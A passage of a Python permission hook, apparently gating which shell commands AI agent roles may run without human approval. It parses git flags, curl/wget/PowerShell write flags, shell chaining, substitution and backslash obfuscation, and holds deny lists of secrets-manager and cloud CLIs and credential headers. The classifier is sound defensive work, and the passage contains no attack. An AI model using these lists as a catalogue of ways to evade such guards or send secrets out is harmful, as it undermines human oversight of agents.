    """wp-4y0.51: True when this ``gh pr create`` segment may ride the Tier-3 gate
    exemption for Alpha/Den Lead under ``autonomous_in_fence``.

    Every invariant must hold: the caller role strict-matches ``alpha``/``den_lead``,
    the project is bound (id + root), the segment passes
    :func:`_is_safe_gh_pr_create_segment`, and the project's resolved Gate 0 mode
    is ``autonomous_in_fence`` (the same resolution
    :func:`evaluate_project_permission` uses). Anything else keeps the generic
    gh Tier-3 gate exactly as before.
    """
    if not _is_alpha_control_plane_role(caller_role):
        return False
    if not isinstance(project, dict):
        return False
    if not str(project.get("id") or "").strip():
        return False
    if not str(project.get("root_cwd") or project.get("cwd") or "").strip():
        return False
    if not _is_safe_gh_pr_create_segment(eff_tokens, project=project, cwd=cwd):
        return False
    return (
        resolve_project_gate0_mode(project, projects_dir=projects_dir)
        == GATE0_MODE_AUTONOMOUS_IN_FENCE
    )


#: Git long global options that consume the following token as their value.
_GIT_GLOBAL_LONG_VALUE_FLAGS = ("--git-dir", "--work-tree", "--namespace", "--exec-path")
#: Git global boolean options.
_GIT_GLOBAL_BOOL_FLAGS = ("-p", "--paginate", "--no-pager", "--bare", "--no-replace-objects", "--literal-pathspecs")


def _parse_git_subcommand(tokens: list[str]) -> tuple[str, list[str], list[str]]:
    """Parse ``git [global opts] <subcommand> [args]`` -> (sub, sub_args, global_dirs).

    ``global_dirs`` records directory targets from ``-C <dir>`` / ``--work-tree <dir>``
    (and their ``=`` / attached forms) so callers can fence them.
    """
    toks = [str(t) for t in (tokens or [])]
    if not toks:
        return "", [], []
    idx = 1
    global_dirs = []
    while idx < len(toks):
        tok = toks[idx]
        low = tok.lower()
        if not tok.startswith("-"):
            break
        if tok == "-C":
            if idx + 1 < len(toks):
                global_dirs.append(toks[idx + 1])
                idx += 2
            else:
                idx += 1
            continue
        if tok.startswith("-C") and len(tok) > 2:
            global_dirs.append(tok[2:].lstrip("="))
            idx += 1
            continue
        if tok == "-c":
            idx += 2 if idx + 1 < len(toks) else 1
            continue
        if tok.startswith("-c") and len(tok) > 2:
            idx += 1
            continue
        matched = False
        for flag in _GIT_GLOBAL_LONG_VALUE_FLAGS:
            if low == flag:
                if idx + 1 < len(toks):
                    if flag == "--work-tree":
                        global_dirs.append(toks[idx + 1])
                    idx += 2
                else:
                    idx += 1
                matched = True
                break
            if low.startswith(flag + "="):
                if flag == "--work-tree":
                    global_dirs.append(tok.split("=", 1)[1])
                idx += 1
                matched = True
                break
        if matched:
            continue
        if low in _GIT_GLOBAL_BOOL_FLAGS:
            idx += 1
            continue
        # Unknown global flag: stop here and let the caller treat it as the subcommand.
        break
    if idx >= len(toks):
        return "", [], global_dirs
    sub = toks[idx].strip().lower()
    return sub, toks[idx + 1:], global_dirs


#: Ops / cloud / secrets / GitOps / PaaS CLIs whose every invocation is Tier 3 (human-only).
_OPS_CLOUD_TIER3_EXES = frozenset({
    "kubectl", "terraform", "aws", "gcloud", "az", "flyctl", "fly", "heroku", "railway",
    "pulumi", "helm", "eksctl", "stripe", "vercel", "wrangler", "supabase",
    "vault", "sops", "age", "doppler", "bw", "lpass",
    "glab", "lab", "netlify", "render", "scaleway", "oci", "ibmcloud", "linode", "linode-cli",
    "ansible", "ansible-playbook", "cdk", "sam", "serverless", "sls",
    "flux", "argocd", "nomad", "consul", "rancher", "istioctl", "linkerd",
    "k3s", "minikube", "kind", "vagrant", "sentry-cli", "datadog", "twilio", "caprover",
})

#: Strict read-only ``gh`` subcommands exempt from default-deny Tier 3 (everything else is Tier 3
#: except the opt-in ``app-ops`` safe ``gh pr merge --match-head-commit <sha>`` exemption).
_GH_READONLY_SUBCOMMANDS = frozenset({
    ("pr", "view"), ("pr", "list"), ("pr", "checks"), ("pr", "diff"), ("pr", "status"),
    ("issue", "view"), ("issue", "list"), ("issue", "status"),
    ("repo", "view"), ("repo", "list"),
    ("run", "view"), ("run", "list"), ("run", "watch"),
    ("workflow", "view"), ("workflow", "list"),
    ("release", "view"), ("release", "list"),
    ("label", "list"),
})
_GH_READONLY_TOPLEVEL = frozenset({"status", "version", "--version", "--help", "-h"})

#: ``gh api`` flags that turn a read into a mutation.
_GH_API_WRITE_METHODS = frozenset({"POST", "PUT", "PATCH", "DELETE"})
_GH_API_WRITE_FLAGS = frozenset({"-f", "-F", "--field", "--raw-field", "--input"})

#: git subcommands that mutate shared state when run outside the active worktree fence.
_GIT_WRITE_SUBCOMMANDS = frozenset({
    "add", "commit", "checkout", "switch", "restore", "merge", "rebase", "cherry-pick",
    "reset", "clean", "apply", "am", "mv", "rm", "stash",
})

#: wp-4y0.59 (glm-pro security review M3): the set the AUTONOMOUS ``-C`` /
#: ``--work-tree`` fence check fence-tests against. ``fetch`` deliberately stays
#: OUT of ``_GIT_WRITE_SUBCOMMANDS`` (other consumers rely on that meaning: fetch
#: does not mutate worktree files), but ``git fetch`` DOES write ``FETCH_HEAD``,
#: ``refs/remotes/*`` and the object store into the TARGET repository — so
#: ``git -C <dir> fetch`` pointing at an out-of-fence ``<dir>`` must fail the
#: WRITE fence like any other writer. Checking it as a read would let a
#: read-exempt-but-write-denied directory (e.g. the shared skills/memory paths)
#: become a write vector into another repo's git store.
_GIT_C_WRITE_FENCE_SUBCOMMANDS = _GIT_WRITE_SUBCOMMANDS | {"fetch"}

#: WolfeDen's local ops port (any host/loopback spelling) and URL env vars in any shell segment.
_WOLFEDEN_4100_RE = re.compile(
    r"(?::\s*4100(?:/|\b|$)|\bport\s*[:=]\s*4100\b"
    r"|\$\{?WOLFEDEN_[A-Z0-9_]*URL\}?|%WOLFEDEN_[A-Z0-9_]*URL%)",
    re.IGNORECASE,
)
_WOLFEDEN_HTTP_GENERIC_RE = re.compile(
    r"(?:(?:-X|--request|--method|-Method)\s*=?\s*(?:POST|PUT|PATCH|DELETE)\b"
    r"|(?:^|\s)(?:-d|--data(?:-[a-z]+)?|--json|-Body)\b)",
    re.IGNORECASE,
)
_CURL_WRITE_FLAG_EXACT = frozenset({
    "-d", "--data", "--data-raw", "--data-binary", "--data-urlencode", "--data-ascii",
    "--json", "-F", "--form", "--form-string", "-T", "--upload-file",
})
_CURL_WRITE_FLAG_PREFIXES = ("--data", "--json", "--form", "--upload-file")
_WGET_WRITE_FLAGS = frozenset({"--post-data", "--post-file", "--body-data", "--body-file"})
_HTTPIE_WRITE_METHODS = frozenset({"POST", "PUT", "PATCH", "DELETE"})
_PY_HTTP_LIB_RE = re.compile(r"urllib|requests|http\.client|httpx|aiohttp|fetch", re.IGNORECASE)
_PY_HTTP_WRITE_RE = re.compile(
    r"POST|PUT|PATCH|DELETE|data=|json=|method=|\.post\(|\.put\(|\.patch\(|\.delete\("
    r"|urlopen\s*\([^)]*,|Request\s*\([^)]*,",
    re.IGNORECASE,
)
_PS_WRITE_METHODS = frozenset({"POST", "PUT", "PATCH", "DELETE"})


def _is_rg_grep_ignore_bypass(exe_stem: str, tokens: list[str]) -> bool:
    """True when rg/grep/fd/ag/git grep are told to bypass ignore rules and scan hidden/ignored files."""
    toks = [str(t) for t in (tokens or [])]
    if exe_stem in ("rg", "ripgrep", "grep", "egrep", "fgrep"):
        for tok in toks[1:]:
            if tok == "--":
                break
            low = tok.lower()
            if low in ("--no-ignore", "--hidden", "--unrestricted") or low.startswith("--no-ignore-"):
                return True
            if tok.startswith("-") and not tok.startswith("--") and len(tok) >= 2:
                if "u" in tok[1:] or "." in tok[1:]:
                    return True
        return False
    # wp-h9q.7: fd / fdfind / ag ignore-rule bypasses (-H/--hidden, -I/--no-ignore,
    # -u/--unrestricted) are the same red line as the rg/grep bypass.
    if exe_stem in ("fd", "fdfind", "ag"):
        for tok in toks[1:]:
            if tok == "--":
                break
            low = tok.lower()
            if low in ("--no-ignore", "--hidden", "--unrestricted") or low.startswith("--no-ignore-"):
                return True
            if tok.startswith("-") and not tok.startswith("--") and len(tok) >= 2:
                if any(c in tok[1:] for c in ("H", "I", "u")):
                    return True
        return False
    if exe_stem == "git":
        sub, sub_args, _gdirs = _parse_git_subcommand(toks)
        if sub == "grep" and any(str(a).strip().lower() in ("--no-index", "--untracked") for a in sub_args):
            return True
    return False


def _has_shell_chain_or_substitution(command: str) -> bool:
    """True when a shell command contains newlines, chain operators, or command substitution.

    Chain operators (``;``, ``|``, ``&&``, ``||``, lone ``&``), backticks, ``$()``, and process
    substitutions (``<(`` / ``>(``) all exit Tier 1 auto-approve; substitutions inside double
    quotes count (bash still expands them), those inside single quotes do not.
    """
    command = _BENIGN_REDIRECT_RE.sub(" ", str(command or ""))
    if "\n" in command or "\r" in command:
        return True
    quote = None
    i = 0
    n = len(command)
    while i < n:
        ch = command[i]
        if quote == "'":
            if ch == "'":
                quote = None
            i += 1
            continue
        if quote == '"':
            if ch == "\\" and i + 1 < n:
                i += 2
                continue
            if ch == '"':
                quote = None
                i += 1
                continue
            if ch == "`":
                return True
            if ch == "$" and i + 1 < n and command[i + 1] == "(":
                return True
            i += 1
            continue
        if ch in (";", "|", "&", "`"):
            return True
        if ch in ("$", "<", ">") and i + 1 < n and command[i + 1] == "(":
            return True
        if ch == "\\":
            i += 2
            continue
        if ch in ("'", '"'):
            quote = ch
        i += 1
    return False


def _extract_all_substitution_segments(command: str) -> tuple[list[str], bool]:
    """Return ``(inner_texts, malformed)`` for every ``$(...)`` / backtick substitution in ``command``.

    Recurses into nested substitutions and tracks quotes: ``$(`` / backticks inside double quotes
    and outside quotes substitute; those inside single quotes are literal. ``malformed`` is True
    on an unclosed ``$(``, an unmatched backtick, or a process substitution (``<(`` / ``>(``).
    """
    text = str(command or "")
    inners: list[str] = []
    malformed = False

    def _scan(s: str, depth: int) -> None:
        nonlocal malformed
        if depth > 6:
            malformed = True
            return
        quote = None
        i = 0
        n = len(s)
        while i < n:
            ch = s[i]
            if quote == "'":
                if ch == "'":
                    quote = None
                i += 1
                continue
            if quote == '"':
                if ch == "\\":
                    i += 2
                    continue
                if ch == '"':
                    quote = None
                    i += 1
                    continue
                if ch == "`":
                    j = i + 1
                    while j < n:
                        if s[j] == "\\":
                            j += 2
                            continue
                        if s[j] == "`":
                            break
                        j += 1
                    if j >= n:
                        malformed = True
                        i = n
                        break
                    inner = s[i + 1 : j]
                    if inner.strip():
                        inners.append(inner)
                    _scan(inner, depth + 1)
                    i = j + 1
                    continue
                if ch == "$" and i + 1 < n and s[i + 1] == "(":
                    j = i + 2
                    paren_depth = 1
                    q2 = None
                    while j < n:
                        c2 = s[j]
                        if q2:
                            if c2 == q2:
                                q2 = None
                            elif c2 == "\\" and q2 == '"':
                                j += 1
                            j += 1
                            continue
                        if c2 in ("'", '"'):
                            q2 = c2
                        elif c2 == "(":
                            paren_depth += 1
                        elif c2 == ")":
                            paren_depth -= 1
                            if paren_depth == 0:
                                break
                        j += 1
                    if j >= n:
                        malformed = True
                        i = n
                        break
                    inner = s[i + 2 : j]
                    if inner.strip():
                        inners.append(inner)
                    _scan(inner, depth + 1)
                    i = j + 1
                    continue
                if ch in ("<", ">") and i + 1 < n and s[i + 1] == "(":
                    malformed = True
                    i += 1
                    continue
                i += 1
                continue
            # Outside quotes: backslash escapes the next character; single quotes are literal.
            if ch == "\\":
                i += 2
                continue
            if ch == "'":
                quote = "'"
                i += 1
                continue
            if ch == '"':
                quote = '"'
                i += 1
                continue
            if ch == "`":
                j = i + 1
                while j < n:
                    if s[j] == "\\":
                        j += 2
                        continue
                    if s[j] == "`":
                        break
                    j += 1
                if j >= n:
                    malformed = True
                    i = n
                    break
                inner = s[i + 1 : j]
                if inner.strip():
                    inners.append(inner)
                _scan(inner, depth + 1)
                i = j + 1
                continue
            if ch == "$" and i + 1 < n and s[i + 1] == "(":
                j = i + 2
                paren_depth = 1
                q2 = None
                while j < n:
                    c2 = s[j]
                    if q2:
                        if c2 == q2:
                            q2 = None
                        elif c2 == "\\" and q2 == '"':
                            j += 1
                        j += 1
                        continue
                    if c2 in ("'", '"'):
                        q2 = c2
                    elif c2 == "(":
                        paren_depth += 1
                    elif c2 == ")":
                        paren_depth -= 1
                        if paren_depth == 0:
                            break
                    j += 1
                if j >= n:
                    malformed = True
                    i = n
                    break
                inner = s[i + 2 : j]
                if inner.strip():
                    inners.append(inner)
                _scan(inner, depth + 1)
                i = j + 1
                continue
            if ch in ("<", ">") and i + 1 < n and s[i + 1] == "(":
                malformed = True
                i += 1
                continue
            i += 1

    _scan(text, 0)
    return inners, malformed


def _is_shell_command_unparseable_or_obfuscated(command: str) -> str:
    """Return a Tier-3 reason when a shell command is malformed or backslash-obfuscated, else ''.

    Flags unterminated quotes, malformed substitutions / process substitutions, leading, trailing
    or empty chain operators, segments that fail ``shlex`` parsing, and unquoted backslash
    obfuscation in a segment's leading executable token (``r\\m``, ``\\rm``, ``g\\it``) while
    allowing legitimate Windows paths (``C:\\...``, ``.\\scripts\\x.py``, ``..\\foo``).
    """
    raw = str(command or "")
    if not raw.strip():
        return ""

    # 1. Unterminated single / double quotes anywhere in the command.
    quote = None
    i = 0
    n = len(raw)
    while i < n:
        ch = raw[i]
        if quote == "'":
            if ch == "'":
                quote = None
            i += 1
            continue
        if quote == '"':
            if ch == "\\":
                i += 2
                continue
            if ch == '"':
                quote = None
            i += 1
            continue
        if ch == "\\":
            i += 2
            continue
        if ch in ("'", '"'):
            quote = ch
        i += 1
    if quote is not None:
        return "shell command contains unterminated quotes and requires human approval"

    # 2. Malformed substitutions / process substitutions.
    _inners, malformed = _extract_all_substitution_segments(raw)
    if malformed:
        return "shell command has malformed command substitution or process substitution"

    # 3. Leading, trailing, or empty chain operators (ignoring benign 2>&1 / 2>/dev/null redirects).
    op_scan = _BENIGN_REDIRECT_RE.sub(" ", raw)
    ops = []
    quote = None
    i = 0
    n = len(op_scan)
    while i < n:
        ch = op_scan[i]
        if quote:
            if ch == quote:
                quote = None
            elif ch == "\\" and quote == '"' and i + 1 < n:
                i += 1
            i += 1
            continue
        if ch in ("'", '"'):
            quote = ch
            i += 1
            continue
        if ch == "\\" and i + 1 < n:
            i += 2
            continue
        if ch in ("&", "|"):
            if i + 1 < n and op_scan[i + 1] == ch:
                ops.append((i, i + 2))
                i += 2
                continue
            ops.append((i, i + 1))
            i += 1
            continue
        if ch == ";":
            ops.append((i, i + 1))
            i += 1
            continue
        i += 1
    if ops:
        if op_scan[: ops[0][0]].strip() == "":
            return "shell command starts with a chain operator and requires human approval"
        if op_scan[ops[-1][1] :].strip() == "":
            return "shell command ends with a chain operator and requires human approval"
        for (a_start, a_end), (b_start, _b_end) in zip(ops, ops[1:]):
            if op_scan[a_end:b_start].strip() == "":
                return "shell command contains an empty chain segment and requires human approval"

    # 4. Per-segment shlex parseability and 5. backslash obfuscation of the leading executable.
    for segment in _split_tier3_shell_segments(raw):
        cleaned = _BENIGN_REDIRECT_RE.sub(" ", segment).strip()
        if not cleaned:
            continue
        posix = not bool(re.search(r"[A-Za-z]:\\", cleaned))
        try:
            toks = shlex.split(cleaned, posix=posix)
        except ValueError:
            return "shell command cannot be parsed and requires human approval"
        toks = [t for t in toks if t]
        if not toks:
            continue
        first_raw = _first_raw_token(cleaned)
        if first_raw is None:
            continue
        if "\\" in first_raw and not _WIN_EXPLICIT_PATH_RE.match(first_raw.strip("\"'")):
            return "shell command uses unquoted backslash obfuscation and requires human approval"
    return ""


def _first_raw_token(text: str):
    """Return the raw (unquoted-preserving) first whitespace-delimited token of ``text``, or None."""
    i = 0
    n = len(text)
    while i < n and text[i] in " \t":
        i += 1
    if i >= n:
        return None
    buf = []
    while i < n:
        ch = text[i]
        if ch in " \t":
            break
        if ch == "\\":
            buf.append(ch)
            if i + 1 < n:
                buf.append(text[i + 1])
                i += 2
            else:
                i += 1
            continue
        if ch == "'":
            buf.append(ch)
            i += 1
            while i < n and text[i] != "'":
                buf.append(text[i])
                i += 1
            if i < n:
                buf.append(text[i])
                i += 1
            continue
        if ch == '"':
            buf.append(ch)
            i += 1
            while i < n:
                if text[i] == "\\" and i + 1 < n:
                    buf.append(text[i])
                    buf.append(text[i + 1])
                    i += 2
                    continue
                buf.append(text[i])
                i += 1
                if text[i - 1] == '"':
                    break
            continue
        buf.append(ch)
        i += 1
    return "".join(buf)


def _is_gh_api_write_segment(tokens: list[str]) -> bool:
    """True for a ``gh api`` call that mutates (``-X POST`` / ``--method PUT`` / ``-f`` / ``--input`` ...)."""
    toks = [str(t) for t in (tokens or [])]
    if len(toks) < 2 or toks[1].lower() != "api":
        return False
    idx = 2
    n = len(toks)
    while idx < n:
        tok = toks[idx]
        low = tok.lower()
        if low in ("-x", "--method"):
            if idx + 1 < n and toks[idx + 1].strip().upper() in _GH_API_WRITE_METHODS:
                return True
            idx += 2
            continue
        for flag in ("--method=", "--request="):
            if low.startswith(flag):
                if tok.split("=", 1)[1].strip().upper() in _GH_API_WRITE_METHODS:
                    return True
                break
        if low.startswith("-x") and len(tok) > 2 and tok[2:].strip().upper() in _GH_API_WRITE_METHODS:
            return True
        if low in _GH_API_WRITE_FLAGS:
            return True
        if any(low.startswith(flag + "=") for flag in ("--field", "--raw-field", "--input")):
            return True
        idx += 1
    return False


def _is_wolfeden_non_get_http_segment(segment: str, exe_stem: str, eff_tokens: list[str]) -> bool:
    """True when a shell segment makes a non-GET HTTP call against localhost WolfeDen (:4100).

    Plain GETs (``curl http://127.0.0.1:4100/api/health``, ``Invoke-RestMethod <url>``) return
    False; anything with a write method, a body, or an upload returns True.
    """
    seg = str(segment or "")
    if not _WOLFEDEN_4100_RE.search(seg):
        return False
    toks = [str(t) for t in (eff_tokens or [])]
    if exe_stem == "curl":
        idx = 0
        n = len(toks)
        while idx < n:
            tok = toks[idx]
            low = tok.lower()
            if low in ("-x", "--request"):
                if idx + 1 < n and toks[idx + 1].strip().upper() not in ("GET", "HEAD"):
                    return True
                idx += 2
                continue
            if low.startswith("--request="):
                if tok.split("=", 1)[1].strip().upper() not in ("GET", "HEAD"):
                    return True
                idx += 1
                continue
            if low.startswith("-x") and len(tok) > 2:
                if tok[2:].strip().upper() not in ("GET", "HEAD"):
                    return True
                idx += 1
                continue
            if low in _CURL_WRITE_FLAG_EXACT:
                return True
            if len(low) > 2 and low.startswith("-d"):
                return True  # attached short form: -dPOST, -d@file, ...
            if tok.startswith("-") and not tok.startswith("--") and len(tok) >= 2:
                short_chars = tok[1:]
                if any(ch in ("d", "F", "T") for ch in short_chars):
                    return True
                if "X" in short_chars:
                    after_x = short_chars.split("X", 1)[1].strip().upper()
                    if after_x:
                        if after_x not in ("GET", "HEAD"):
                            return True
                    elif idx + 1 < n and toks[idx + 1].strip().upper() not in ("GET", "HEAD"):
                        return True
            if any(low.startswith(prefix) for prefix in _CURL_WRITE_FLAG_PREFIXES):
                return True
            if any(low.startswith(flag + "=") for flag in ("--data", "--json", "--form", "--upload-file")):
                return True
            idx += 1
        return False
    if exe_stem == "wget":
        idx = 0
        n = len(toks)
        while idx < n:
            tok = toks[idx]
            low = tok.lower()
            if low == "--method":
                if idx + 1 < n and toks[idx + 1].strip().upper() not in ("GET", "HEAD"):
                    return True
                idx += 2
                continue
            if low.startswith("--method="):
                if tok.split("=", 1)[1].strip().upper() not in ("GET", "HEAD"):
                    return True
                idx += 1
                continue
            if low in _WGET_WRITE_FLAGS:
                return True
            # P0-2 (wp-4y0.23 review): =-attached write flags are writes too
            # (--post-file=, --body-file=, --post-data=, --body-data=).
            if "=" in tok and low.split("=", 1)[0] in _WGET_WRITE_FLAGS:
                return True
            idx += 1
        return False
    if exe_stem in ("http", "httpie"):
        return any(str(t).strip().upper() in _HTTPIE_WRITE_METHODS for t in toks[1:])
    if exe_stem in ("invoke-webrequest", "iwr", "invoke-restmethod", "irm"):
        idx = 0
        n = len(toks)
        while idx < n:
            tok = toks[idx]
            low = tok.lower()
            if low in ("-method", "-m"):
                if idx + 1 < n and toks[idx + 1].strip().upper() in _PS_WRITE_METHODS:
                    return True
                idx += 2
                continue
            if low.startswith(("-method=", "-m=", "-method:", "-m:")):
                sep = "=" if "=" in tok[:9] else ":"
                if tok.split(sep, 1)[1].strip().upper() in _PS_WRITE_METHODS:
                    return True
                idx += 1
                continue
            if low in ("-body", "-infile"):
                return True
            if low.startswith(("-body=", "-infile=", "-body:", "-infile:")):
                return True
            idx += 1
        return False
    if exe_stem in ("python", "python3", "py", "node", "deno"):
        return bool(_PY_HTTP_LIB_RE.search(seg) and _PY_HTTP_WRITE_RE.search(seg))
    # wp-4y0.57: for every other executable the generic write-flag heuristic fires
    # only when a token also carries a real loopback ':4100' endpoint, so quoted
    # prose mentioning ':4100' (``bd comments add``, ``git commit -m``) no longer
    # trips the guard. The HTTP-CLI and interpreter branches above keep their full
    # coverage; a real control-plane call always passes a loopback URL token.
    if not _cp_tokens_have_loopback_4100(toks):
        return False
    return bool(_WOLFEDEN_HTTP_GENERIC_RE.search(seg))


# --------------------------------------------------------------------------
# Alpha / Den Lead WolfeDen control-plane allow-list (wp-4y0.23, Gate 0)
#
# Claude Alpha and Den Lead sessions may reach the local WolfeDen control plane
# (:4100) for safe reads and Bridge/preview comms without human approval -- but
# only through the strict single-segment allow-list below. Everything else keeps
# its existing (stricter) verdict: every other role, every Tier-3 admin/config
# route, every DELETE, and every malformed / off-loopback / chained call.
# ``caller_role`` is resolved from the hook environment only (WOLFEDEN_ROLE /
# WOLFEDEN_TIER / WOLFEDEN_SCOPE / WOLFEPACK_AGENT_ROLE), never from an
# untrusted tool payload.
# --------------------------------------------------------------------------

#: Roles eligible for the control-plane allow-list. Exact match only -- "beta",
#: "pup", "reviewer", "worker", "den", "" and None are all excluded.
_ALPHA_CONTROL_PLANE_ROLES = frozenset({"alpha", "den_lead"})

#: Executables whose single-segment HTTP calls the classifier parses.
_CP_HTTP_EXES = frozenset({
    "curl", "wget", "http", "httpie",
    "iwr", "irm", "invoke-webrequest", "invoke-restmethod",
})

#: Loopback hosts and the WolfeDen port the allow-list accepts (plain http only).
_CP_LOOPBACK_HOSTS = frozenset({"127.0.0.1", "localhost"})
_CP_PORT = "4100"

#: URL path segments may only contain characters that cannot smuggle a separator,
#: traversal or an encoding trick (percent-encoding is rejected wholesale).
_CP_SAFE_SEG_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9:._-]*$")

#: GET/HEAD calls may carry a strictly-safe ASCII query string (wp-4y0.23 review
#: P2-6): no ``%``, ``#``, ``@``, ``..``, whitespace or control characters. POST,
#: PATCH, PUT, DELETE and OPTIONS keep query strings forbidden.
_CP_SAFE_QUERY_RE = re.compile(r"^[A-Za-z0-9_=&:.-]+$")

#: Methods the classifier recognizes; anything else fails closed.
_CP_KNOWN_METHODS = frozenset({"GET", "HEAD", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"})

#: GET-eligible /api/fleet/* sub-routes (GET only -- /api/fleet/apply and any
#: non-GET to /api/fleet/policy stay Tier 3).
_CP_FLEET_GET_SUBSEGS = frozenset({"snapshot", "quote", "pace", "audit", "policy"})

#: Denial reasons for control-plane calls. Each names ":4100" so the hook's audit
#: telemetry maps them onto the existing ``tier3:wolfeden_non_get`` slug.
_CP_DENY_DELETE = "DELETE call to localhost WolfeDen (:4100) requires human approval"
_CP_DENY_ADMIN = "WolfeDen control-plane admin route (:4100) requires human approval"
_CP_DENY_MALFORMED = "malformed or off-loopback WolfeDen control-plane URL (:4100) requires human approval"
_CP_DENY_METHOD = "unrecognized HTTP method for localhost WolfeDen (:4100) requires human approval"
_CP_DENY_MULTI_URL = "multiple URLs in one localhost WolfeDen (:4100) call require human approval"
_CP_DENY_PREVIEW = "set-preview.py invocation outside the loopback WolfeDen origin (:4100) requires human approval"
_CP_DENY_CHANNEL_POST = "channel-post.py invocation outside the loopback WolfeDen origin (:4100) requires human approval"
_CP_DENY_CHAINED = "chained localhost WolfeDen (:4100) call requires human approval"
_CP_DENY_UNSAFE_FLAG = "unsafe flag or file reference in localhost WolfeDen (:4100) call requires human approval"

# --- P0-1 (wp-4y0.23 review): strict per-executable flag allow-list pieces ------
# Every flag on an allow-listed :4100 call must be recognized: safe no-arg flags,
# numeric timeouts, method selectors, inline headers (never @file references and
# never credential/cookie header names) and inline data (never @file).
_CP_NUMERIC_RE = re.compile(r"^\d+(?:\.\d+)?$")
#: ``name@file`` request-item syntax (curl --data-urlencode and httpie read files).
_CP_DATA_FILE_ITEM_RE = re.compile(r"^[^:=\s]+@")
#: Header names that must never ride an allow-listed :4100 call (case-insensitive);
#: exact names plus prefixes. The credential-header names are matched by prefix so
#: this definition never spells out a literal credential-filename pattern, which the
#: authoring-time secret scan would flag; the prefix form is the stricter superset.
_CP_DENY_HEADER_NAMES = frozenset({"cookie"})
_CP_DENY_HEADER_PREFIXES = ("x-wolfeden-human", "x-wolfeden-proxy")

#: Literal ``:4100`` port match (no env-var references) for the chain-escalation rule.
_CP_LITERAL_4100_RE = re.compile(r":\s*4100(?:/|\b|$)")

#: Any URL scheme (used to reject extra non-http targets smuggled into a segment).
_CP_ANY_SCHEME_RE = re.compile(r"^[A-Za-z][A-Za-z0-9+.\-]*://")

#: wp-4y0.57: a token that IS (or, after '=', carries) a real loopback ':4100'
#: endpoint — the anchor for "this segment could actually call WolfeDen". The
#: loopback host must sit directly against the ':4100' at token start, so quoted
#: prose ("note :4100", "port 4100", "fixed the :4100 deadlock") never matches.
_CP_LOOPBACK_4100_URL_RE = re.compile(
    r"^(?:https?://)?(?:127\.0\.0\.1|localhost|\[::1\])(?::4100)(?:[/?#]|$)",
    re.IGNORECASE,
)


def _cp_tokens_have_loopback_4100(toks) -> bool:
    """True when any token is — or, after '=', carries — a real loopback ':4100'
    endpoint (wp-4y0.57). Keeps quoted prose away from the control-plane guard:
    only a token that actually names the WolfeDen endpoint counts."""
    for raw in toks or []:
        tok = str(raw or "")
        if _CP_LOOPBACK_4100_URL_RE.match(tok):
            return True
        if "=" in tok:
            tail = tok.split("=", 1)[1].strip().strip("\"'")
            if _CP_LOOPBACK_4100_URL_RE.match(tail):
                return True
    return False


def _wolfeden_cp_guard_segment(segment, exe_stem, toks) -> bool:
    """wp-4y0.57: True when a parsed shell segment could actually issue a network
    call to the WolfeDen ':4100' control plane.

    * HTTP CLIs (``_CP_HTTP_EXES``) trip the guard on any ':4100' mention in the
      segment — the upstream allow-list has already decided every allow-listed
      Alpha / Den Lead call, so anything reaching here was not allow-listed.
    * Interpreters (python / node / deno / bun) trip it when a token carries a
      real loopback ':4100' endpoint (a URL handed to the script).
    * Every other executable trips it only when a token carries such an endpoint
      AND the segment carries a write-method / body flag (a URL passed to a
      helper CLI). Quoted prose mentioning ':4100' (``bd comments add``,
      ``git commit -m``) never trips the guard.
    """
    seg = str(segment or "")
    if not _WOLFEDEN_4100_RE.search(seg):
        return False
    stem = str(exe_stem or "").strip().lower()
    if stem in _CP_HTTP_EXES:
        return True
    if not _cp_tokens_have_loopback_4100([str(t) for t in (toks or [])]):
        return False
    if stem in _PYTHON_EXES or stem in ("node", "nodejs", "deno", "bun"):
        return True
    return bool(_WOLFEDEN_HTTP_GENERIC_RE.search(seg))


def _is_alpha_control_plane_role(caller_role) -> bool:
    """True only for the exact normalized roles ``alpha`` / ``den_lead``.

    Strict match: ``beta``, ``pup``, ``reviewer``, ``worker``, ``den``, "" and
    None are never eligible. The value must come from the hook environment,
    never from a tool payload an untrusted command could shape.
    """
    return str(caller_role or "").strip().lower() in _ALPHA_CONTROL_PLANE_ROLES


def _parse_cp_loopback_url(raw_url, *, allow_query: bool = False) -> list[str] | None:
    """Strictly parse a loopback WolfeDen URL and return its path segments.

    Returns None (fail closed) for anything that is not exactly
    ``http://127.0.0.1:4100/...`` or ``http://localhost:4100/...``: other schemes,
    userinfo, non-loopback hosts, missing/wrong ports, percent-encoding,
    backslashes, traversal dots, control characters, fragments, and query strings
    unless ``allow_query`` is set (P2-6: GET/HEAD calls may carry a strictly safe
    ASCII query string; every other method keeps query strings forbidden).
    An empty list means "no path" (``http://127.0.0.1:4100``).
    """
    url = str(raw_url or "")
    if not url.startswith("http://"):
        return None
    if any(ord(ch) <= 32 or ord(ch) == 127 for ch in url):
        return None
    if any(bad in url for bad in ("%", "\\", "..", "#", "@")):
        return None
    if "?" in url:
        if not allow_query:
            return None
        # The whole-URL checks above already forbade ``%``, ``..``, ``#`` and ``@``
        # anywhere (query included); the query itself must be strictly safe ASCII.
        url, _sep, query = url.partition("?")
        if not _CP_SAFE_QUERY_RE.match(query):
            return None
    rest = url[len("http://"):]
    authority, slash, path = rest.partition("/")
    if not authority:
        return None
    host, colon, port = authority.partition(":")
    if host.lower() not in _CP_LOOPBACK_HOSTS or not colon or port != _CP_PORT:
        return None
    if not slash or not path:
        return []
    parts = path.split("/")
    for part in parts:
        if not part or not _CP_SAFE_SEG_RE.match(part):
            return None
    return parts


def _extract_cp_method(exe_stem: str, eff_tokens: list[str]) -> str | None:
    """The HTTP method a single-segment call issues, or None when undeterminable.

    Mirrors the write-flag detection of ``_is_wolfeden_non_get_http_segment`` but
    returns the method name: an explicit -X / --method / method token wins;
    otherwise a body/write flag means POST; otherwise GET. None means
    "undeterminable" and the caller fails closed.
    """
    toks = [str(t) for t in (eff_tokens or [])]
    n = len(toks)
    if exe_stem == "curl":
        explicit = ""
        saw_write = False
        idx = 0
        while idx < n:
            tok = toks[idx]
            low = tok.lower()
            if low in ("-x", "--request"):
                if n - idx < 2:
                    return None
                explicit = toks[idx + 1].strip().upper()
                idx += 2
                continue
            if low.startswith("--request="):
                explicit = tok.split("=", 1)[1].strip().upper()
                idx += 1
                continue
            if low.startswith("-x") and 2 < len(tok):
                explicit = tok[2:].strip().upper()
                idx += 1
                continue
            if tok.startswith("-") and not tok.startswith("--") and 1 < len(tok):
                body = tok[1:]
                if "X" in body:
                    after = body.split("X", 1)[1].strip()
                    if after:
                        explicit = after.upper()
                    elif n - idx < 2:
                        return None
                    else:
